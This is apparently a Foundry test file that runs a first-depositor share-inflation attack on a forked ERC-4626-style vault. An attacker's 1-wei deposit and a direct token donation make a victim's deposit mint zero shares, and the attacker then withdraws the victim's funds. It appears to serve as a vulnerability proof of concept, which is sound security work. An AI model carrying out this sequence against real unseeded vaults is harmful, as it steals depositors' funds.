// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

// Minimal cheatcode surface; no external dependency.
interface Vm {
    function createSelectFork(string calldata url) external returns (uint256);
    function envOr(string calldata name, string calldata defaultValue)
        external
        returns (string memory);
    function envOr(string calldata name, address defaultValue) external returns (address);
    function envOr(string calldata name, uint256 defaultValue) external returns (uint256);
    function store(address target, bytes32 slot, bytes32 value) external;
    function startPrank(address msgSender, address txOrigin) external;
    function stopPrank() external;
}

interface IERC20Like {
    function balanceOf(address account) external view returns (uint256);
    function decimals() external view returns (uint8);
    function approve(address spender, uint256 amount) external returns (bool);
    function transfer(address to, uint256 amount) external returns (bool);
}

interface IVault {
    function totalSupply() external view returns (uint256);
    function underlying() external view returns (address);
    function balanceOf(address account) external view returns (uint256);
    function underlyingBalanceWithInvestment() external view returns (uint256);
}

/// @notice Generic, env-gated fork runner for the first-depositor inflation
/// attack. Set FORK_RPC, VAULT and UNDERLYING, plus either WHALE (an address
/// holding the underlying) or BALANCE_SLOT (the token's balance-mapping slot,
/// usually 0) to fund the simulated users. Without them the test returns, so
/// the normal Foundry gate stays green.
///
/// Example:
///   FORK_RPC=https://arb1.arbitrum.io/rpc \
///   VAULT=0x6476... UNDERLYING=0xf662... WHALE=0x... \
///   forge test --match-test testForkFirstDepositor -vv
contract LiveVaultForkTest {
    Vm private constant vm =
        Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    function testForkFirstDepositor() public {
        string memory rpc = vm.envOr("FORK_RPC", string(""));
        address vaultAddr = vm.envOr("VAULT", address(0));
        address underlying = vm.envOr("UNDERLYING", address(0));
        if (bytes(rpc).length == 0 || vaultAddr == address(0) ||
            underlying == address(0)) {
            return;
        }

        // Select the fork before reading token/vault state.
        vm.createSelectFork(rpc);
        IVault vault = IVault(vaultAddr);
        require(vault.totalSupply() == 0, "vault is not unseeded");

        uint256 unit = 10 ** uint256(IERC20Like(underlying).decimals());
        uint256 victimDeposit = 1000 * unit;
        uint256 donation = victimDeposit + 1;
        address attacker = address(0xA11CE);
        address victim = address(0xB0B);

        address whale = vm.envOr("WHALE", address(0));
        if (whale != address(0)) {
            vm.startPrank(whale, whale);
            require(
                IERC20Like(underlying).transfer(attacker, 1 + donation),
                "attacker funding failed"
            );
            require(
                IERC20Like(underlying).transfer(victim, victimDeposit),
                "victim funding failed"
            );
            vm.stopPrank();
        } else {
            uint256 slot = vm.envOr("BALANCE_SLOT", type(uint256).max);
            if (slot == type(uint256).max) {
                return; // no way to fund the simulated users
            }
            vm.store(
                underlying,
                keccak256(abi.encode(attacker, slot)),
                bytes32(1 + donation)
            );
            vm.store(
                underlying,
                keccak256(abi.encode(victim, slot)),
                bytes32(victimDeposit)
            );
        }

        vm.startPrank(attacker, attacker);
        IERC20Like(underlying).approve(vaultAddr, type(uint256).max);
        (bool firstOk,) = vaultAddr.call(
            abi.encodeWithSignature("deposit(uint256)", uint256(1))
        );
        require(firstOk, "first deposit failed");
        IERC20Like(underlying).transfer(vaultAddr, donation);
        vm.stopPrank();

        require(vault.totalSupply() == 1, "attacker share");
        require(
            IERC20Like(underlying).balanceOf(vaultAddr) == 1 + donation,
            "vault not inflated"
        );

        vm.startPrank(victim, victim);
        IERC20Like(underlying).approve(vaultAddr, victimDeposit);
        (bool victimOk,) = vaultAddr.call(
            abi.encodeWithSignature("deposit(uint256)", victimDeposit)
        );
        require(victimOk, "victim deposit failed");
        vm.stopPrank();

        require(vault.balanceOf(victim) == 0, "victim minted shares");
        require(IERC20Like(underlying).balanceOf(victim) == 0, "victim kept funds");

        uint256 before = IERC20Like(underlying).balanceOf(attacker);
        vm.startPrank(attacker, attacker);
        (bool withdrawOk,) = vaultAddr.call(
            abi.encodeWithSignature("withdraw(uint256)", uint256(1))
        );
        vm.stopPrank();
        require(withdrawOk, "withdraw failed");

        uint256 out = IERC20Like(underlying).balanceOf(attacker) - before;
        require(out == 2 * victimDeposit + 2, "unexpected payout");
    }
}
